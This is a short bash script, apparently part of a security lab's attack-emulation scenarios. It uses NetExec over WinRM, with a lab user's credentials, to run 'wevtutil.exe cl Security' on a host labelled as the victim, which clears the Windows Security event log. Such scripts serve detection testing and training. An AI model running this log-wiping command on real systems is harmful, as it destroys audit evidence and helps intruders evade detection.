#!/usr/bin/env bash
set -uo pipefail
cd "$(dirname "$0")"
source ../lab.env 2>/dev/null || { echo "copy scenarios/lab.env.example to scenarios/lab.env"; exit 1; }
nxc winrm "$VICTIM_WIN" -u jdoe -p "$JDOE_PASS" -x 'wevtutil.exe cl Security'
